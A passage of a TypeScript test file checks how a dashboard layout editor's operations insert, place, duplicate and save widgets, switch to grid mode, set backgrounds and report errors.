	const gauge = { type: 'gauge', w: 100, h: 100 };

	it('puts what has no place on a free one, spaced like the rest', () => {
		const monitor = { ...emptyMonitor(), floating: [free('a', { x: 40, y: 40, w: 100, h: 100 })] };
		monitor.root.children = [leaf(createWidget('clock', 'flow'))];
		const { errors, monitor: after } = run(
			monitor,
			[
				{ op: 'insert', node: gauge },
				{ op: 'insert', node: gauge, at: 'bottom right' },
				{ op: 'insert', node: { ...gauge, ref: 'mid' }, at: 'center' },
				{ op: 'insert', node: gauge, at: { side: 'below', of: '$mid' } },
				{
					op: 'insert',
					node: { kind: 'col', children: [gauge] },
					at: 'top right',
					size: { w: 200, h: 90 }
				}
			],
			{ boxes: { flow: { x: 174, y: 40, w: 100, h: 100 }, a: { x: 40, y: 40, w: 110, h: 100 } } }
		);
		expect(errors).toEqual([]);
		expect(after.floating.map(rectOf)).toEqual([
			[40, 40, 100, 100],
			[298, 40, 100, 100],
			[860, 660, 100, 100],
			[450, 350, 100, 100],
			[450, 474, 100, 100],
			[760, 40, 200, 90]
		]);
	});

	it('sizes a new block by what is in it', () => {
		const block = { kind: 'col', children: [gauge, gauge] };
		const { errors, monitor } = run(emptyMonitor(), [{ op: 'insert', node: block, at: 'top' }]);
		expect(errors).toEqual([]);
		const [, , w, h] = rectOf(monitor.floating[0]);
		expect(w).toBeGreaterThanOrEqual(100);
		expect(h).toBeGreaterThanOrEqual(200);
	});

	it('works in cells once grid mode is on', () => {
		const monitor = { ...emptyMonitor(), floating: [free('a', { x: 40, y: 40, w: 100, h: 100 })] };
		const grid = { op: 'setMode', mode: 'grid', grid: { cols: 8, gap: 20 } };
		const cell = { col: 3, row: 2, w: 2, h: 1 };
		const { errors, monitor: after } = run(monitor, [
			grid,
			{ op: 'insert', node: gauge, at: cell },
			{ op: 'insert', node: gauge, at: { col: 8, row: 1 } },
			{ op: 'insert', node: gauge, at: 'top left' },
			{ op: 'place', id: 'a', rect: { x: 500, y: 600, w: 90, h: 90 } }
		]);
		expect(errors).toEqual([]);
		expect(after.grid).toEqual({ cols: 8, gap: 20 });
		const spans = after.floating.map((node) =>
			spanOf(floatingBox(node), cellsOf(after.grid!, area))
		);
		expect(spans).toEqual([
			{ col: 2, row: 1, w: 2, h: 1 },
			{ col: 7, row: 0, w: 1, h: 1 },
			{ col: 1, row: 0, w: 1, h: 1 },
			{ col: 4, row: 4, w: 1, h: 1 }
		]);
		// Changing one thing keeps the other, and turning it off moves nothing.
		const off = run(after, [
			{ op: 'setMode', mode: 'grid', grid: { gap: 10 } },
			{ op: 'setMode', mode: 'free' }
		]).monitor;
		expect(off.mode).toBe('free');
		expect(run(after, [{ op: 'setMode', mode: 'grid', grid: { gap: 10 } }]).monitor.grid).toEqual({
			cols: 8,
			gap: 10
		});
		expect(run(monitor, [{ op: 'setMode', mode: 'grid', grid: {} }]).monitor.grid).toEqual({
			cols: 6,
			gap: 24
		});
	});

	it('says what is wrong with a place in cells', () => {
		const put = { op: 'insert', node: gauge, at: { col: 2, row: 2 } };
		expect(run({ ...emptyMonitor(), mode: 'free' }, [put]).errors[0]).toContain(
			'turn it on with setMode'
		);
		const grid = { op: 'setMode', mode: 'grid', grid: { cols: 4 } };
		expect(
			run(emptyMonitor(), [grid, { ...put, at: { col: 4, row: 1, w: 2 } }]).errors[0]
		).toContain('the grid is 4 × ');
		expect(run(emptyMonitor(), [grid], { docksOnly: true }).errors[0]).toContain('studio_open');
		expect(applyStudioOps(emptyMonitor(), decodeStudioOps([grid]), () => 'x').errors[0]).toContain(
			'nothing is measured'
		);
		for (const at of [{ col: 0, row: 1 }, { col: 1 }, { col: 1, row: 1, x: 2 }])
			expect(() => decodeStudioOps([{ ...put, at }])).toThrow('at');
		for (const bad of [4, { cols: 0 }, { gap: 101 }, { rows: 3 }])
			expect(() => decodeStudioOps([{ op: 'setMode', mode: 'grid', grid: bad }])).toThrow('cols');
	});

	it('still docks into a container, and takes one kind of place at a time', () => {
		const into = run(emptyMonitor(), [{ op: 'insert', parent: 'root', node: gauge }]);
		expect(into.monitor.root.children).toHaveLength(1);
		const wrong = run(emptyMonitor(), [
			{ op: 'insert', parent: 'root', at: 'top', node: gauge },
			{ op: 'insert', at: { side: 'left', of: 'nope' }, node: gauge },
			{ op: 'insert', at: 'top', node: { type: 'nope' } }
		]);
		expect(wrong.errors).toMatchObject([
			expect.stringContaining('use one of "rect", "at" and "parent"'),
			expect.stringContaining('nothing on screen called "nope"'),
			expect.stringContaining('no widget type "nope"')
		]);
	});

	it('places a node in words, beside one in the layout too', () => {
		const monitor = { ...emptyMonitor(), floating: [free('a', { x: 40, y: 40, w: 100, h: 100 })] };
		monitor.root.children = [leaf(createWidget('clock', 'flow'))];
		const boxes = { flow: { x: 300, y: 300, w: 100, h: 50 } };
		const { errors, monitor: after } = run(
			monitor,
			[{ op: 'place', id: 'a', at: { side: 'right', of: 'flow' } }],
			{ boxes }
		);
		expect(errors).toEqual([]);
		expect(rectOf(after.floating[0])).toEqual([424, 300, 100, 100]);
		expect(run(monitor, [{ op: 'place', id: 'a' }], { boxes }).errors[0]).toContain(
			'"rect" or "at"'
		);
		const blind = applyStudioOps(monitor, [{ op: 'place', id: 'a', at: 'top' }], ids());
		expect(blind.errors[0]).toContain('nothing is measured');
	});

	it('duplicates a free widget beside it, and one in the layout after it', () => {
		const monitor = { ...emptyMonitor(), floating: [free('a', { x: 40, y: 40, w: 100, h: 100 })] };
		monitor.root.children = [
			leaf(createWidget('clock', 'one')),
			leaf(createWidget('clock', 'two')),
			leaf(group('g', { w: 9, h: 9 }, container('in', 'row', [leaf(createWidget('text', 't'))])))
		];
		const boxes = { one: { x: 500, y: 500, w: 100, h: 50 } };
		const done = run(
			monitor,
			[
				{ op: 'duplicate', id: 'a', ref: 'copy' },
				{ op: 'setSensor', id: '$copy', sensor: 'mem.used' },
				{ op: 'duplicate', id: 'one' },
				{ op: 'duplicate', id: 'one', at: 'bottom left' },
				{ op: 'duplicate', id: 'g/t' }
			],
			{ boxes }
		);
		expect(done.errors).toEqual([]);
		expect(done.addedIds).toHaveLength(4);
		expect(done.monitor.floating.map(rectOf)).toEqual([
			[40, 40, 100, 100],
			[40, 164, 100, 100],
			[40, 710, 100, 50]
		]);
		expect(done.monitor.floating[1].unit).toMatchObject({ sensor: 'mem.used' });
		expect(done.monitor.root.children[1].id).toBe(done.addedIds[1]);
		const inside = (done.monitor.root.children[3] as Leaf & { unit: Group }).unit
			.child as Container;
		expect(inside.children).toHaveLength(2);
		const wrong = run(monitor, [
			{ op: 'duplicate', id: 'nope' },
			{ op: 'duplicate', id: 'g/t', at: 'top' },
			{ op: 'duplicate', id: 'a', ref: 'r' },
			{ op: 'duplicate', id: 'a', ref: 'r' }
		]).errors;
		expect(wrong[0]).toContain('to copy');
		expect(wrong[1]).toContain('leave out "at"');
		expect(wrong[2]).toContain('used twice');
	});

	it('keeps something of the layout as a saved widget, usable in the same batch', () => {
		const monitor = { ...emptyMonitor(), floating: [free('a', { x: 40, y: 40, w: 100, h: 100 })] };
		const titled = { ...group('g', { w: 80, h: 40 }, leaf(createWidget('text', 't'))), css: 'x{}' };
		monitor.root.children = [
			container('row', 'row', [leaf(createWidget('clock', 'c'))]),
			leaf(titled),
			leaf(group('plain', { w: 8, h: 4 }, leaf(createWidget('text', 't'))))
		];
		const done = run(monitor, [
			{ op: 'saveWidget', id: 'a', name: ' Dial ' },
			{ op: 'saveWidget', id: 'row', name: 'Row' },
			{ op: 'saveWidget', id: 'g', name: 'Title' },
			{ op: 'saveWidget', id: 'plain', name: 'Plain' },
			{ op: 'insert', node: { widget: 'Dial' }, at: { side: 'below', of: 'grp-2' } },
			{ op: 'insert', node: { ...gauge, ref: 'made' } },
			{ op: 'saveWidget', id: '$made', name: 'Made' },
			{ op: 'setTokens', id: '$made', tokens: { '--np-accent': '#fff' } }
		]);
		expect(done.errors).toEqual([]);
		expect(done.library!.defs.map((d) => [d.name, d.css])).toEqual([
			['Dial', undefined],
			['Row', undefined],
			['Title', 'x{}'],
			['Plain', undefined],
			['Made', undefined]
		]);
		const dial = done.monitor.floating[0].unit as Group;
		expect(dial).toMatchObject({ def: done.library!.defs[0].id, config: { x: 40, y: 40 } });
		expect((done.monitor.root.children[1] as Leaf).unit).not.toHaveProperty('css', 'x{}');
		const wrong = run(
			done.monitor,
			[
				{ op: 'saveWidget', id: 'root', name: 'New' },
				{ op: 'saveWidget', id: done.monitor.floating[0].id, name: 'dial' },
				{ op: 'saveWidget', id: done.monitor.floating[0].id, name: 'New' }
			],
			{ library: done.library }
		).errors;
		expect(wrong[0]).toContain('cannot be saved');
		expect(wrong[1]).toContain('already has "dial"');
		expect(wrong[2]).toContain('already a copy');
		expect(
			run(monitor, [{ op: 'saveWidget', id: 'a', name: 'New' }], { docksOnly: true }).errors[0]
		).toContain('studio_open {}');
	});

	it('changes the background with colors and files only', () => {
		const set = (background: unknown) => [{ op: 'setBackground', background }];
		const done = run(emptyMonitor(), set({ kind: 'image', src: 'a.jpg', dim: 0.3 }));
		expect(done.monitor.background).toEqual({ kind: 'image', src: 'a.jpg', dim: 0.3 });
		expect(run(done.monitor, set(null)).monitor.background).toBeUndefined();
		expect(run(emptyMonitor(), set({ kind: 'color', src: '#123' })).errors).toEqual([]);
		for (const bad of [
			{ kind: 'web', src: 'https://example.test' },
			{ kind: 'image', src: 'https://example.test/a.png' },
			{ kind: 'color', src: 'url(x)' },
			{ kind: 'color', src: '#123', other: 1 },
			{ kind: 'nope' }
		])
			expect(() => decodeStudioOps(set(bad))).toThrow('must be null');
		expect(run(emptyMonitor(), set(null), { docksOnly: true }).errors[0]).toContain('monitor');
	});

	it('shows readings in a fitting way when none is given, and names them after their sensor', () => {
		const done = run(emptyMonitor(), [
			{
				op: 'insert',
				node: {
					type: 'readings',
					config: { rows: [{ sensor: 'cpu.total' }, { sensor: 'net.down' }, { formula: '1+1' }] }
				}
			},
			{ op: 'insert', node: { type: 'gauge', sensor: 'mem.used' } },
			{ op: 'insert', node: { type: 'readings', config: { rows: 'x' } } },
			{ op: 'insert', node: { type: 'readings', config: { rows: [3] } } }
		]);
		expect(done.errors).toHaveLength(2);
		const [rows, dial] = done.monitor.floating.map(({ unit }) => (unit as WidgetInstance).config!);
		expect((rows.rows as { show: string }[]).map((r) => r.show)).toEqual([
			'bar',
			'graph',
			'number'
		]);
		expect(dial.label).toBe('Memory');
	});
});

it('needs a measured screen for places in words and for copies of free widgets', () => {
	const rect = { x: 0, y: 0, w: 10, h: 10 };
	const monitor = {
		...emptyMonitor(),
		floating: [leaf({ ...createWidget('gauge', 'a'), rect })]
	};
	const { errors } = run(monitor, [
		{ op: 'insert', at: 'top', node: { type: 'gauge' } },
		{ op: 'duplicate', id: 'a' }
	]);
	expect(errors[0]).toContain('nothing is measured yet');
	expect(errors[1]).toContain('cannot be copied there');
});

it('refuses settings of a widget whose plugin is off, and takes readings without their rows', () => {
	const monitor = emptyMonitor();
	monitor.root.children = [
		leaf({ ...createWidget('text', 'odd'), type: 'gone.widget' }),
		leaf(createWidget('readings', 'r'))
	];
	const { errors, monitor: after } = run(monitor, [
		{ op: 'setConfig', id: 'odd', config: { label: 'x' } },
		{ op: 'setConfig', id: 'r', config: { smooth: true } }
	]);
	expect(errors).toEqual([expect.stringMatching(/^ops\[0\] setConfig: unknown widget type/)]);
	expect(after.root.children).toHaveLength(2);
});

it('points only the ref of what was saved at its copy', () => {
	const gauge = (ref: string) => ({ op: 'insert', node: { ref, type: 'gauge' } });
	const { refs, monitor, errors } = run(emptyMonitor(), [
		gauge('one'),
		gauge('two'),
		{ op: 'saveWidget', id: '$one', name: 'One' }
	]);
	expect(errors).toEqual([]);
	expect(monitor.root.children.map(({ id }) => id)).toEqual([refs.one, refs.two]);
});

it('uses the size a widget has by then, and the default one where nothing is measured', () => {
	const rect = { x: 40, y: 40, w: 100, h: 100 };
	const monitor = {
		...emptyMonitor(),
		floating: [leaf({ ...createWidget('gauge', 'a'), rect })]
	};
	monitor.root.children = [leaf(createWidget('clock', 'c'))];
	const done = applyStudioOps(
		monitor,
		decodeStudioOps([
			{ op: 'place', id: 'a', rect: { x: 40, y: 40, w: 300, h: 200 } },
			{ op: 'duplicate', id: 'a' },
			{ op: 'place', id: 'a', at: 'top right' },
			{ op: 'saveWidget', id: 'a', name: 'Big' },
			{ op: 'duplicate', id: 'c', at: 'bottom left' }
		]),
		ids(),
		undefined,
		undefined,
		undefined,
		false,
		{ area: { x: 0, y: 0, w: 1920, h: 1080 }, boxes: new Map([['a', rect]]) }
	);
	expect(done.errors).toEqual([]);
	const boxes = done.monitor.floating.map((node) => floatingBox(node, done.library));
	expect(boxes).toContainEqual({ x: 40, y: 264, w: 300, h: 200 });
	expect(boxes.filter(({ w, h }) => w === 300 && h === 200)).toHaveLength(2);
	expect(done.library!.defs[0].size).toEqual({ w: 300, h: 200 });
});

it('forgets the ids of what a saved widget took in', () => {
	const { refs, addedIds, errors } = run(emptyMonitor(), [
		{
			op: 'insert',
			node: { ref: 'box', kind: 'row', children: [{ ref: 'in', type: 'gauge' }] }
		},
		{ op: 'saveWidget', id: '$box', name: 'Box' }
	]);
	expect(errors).toEqual([]);
	expect(refs).toEqual({ box: addedIds[0] });
	expect(addedIds).toHaveLength(1);
});
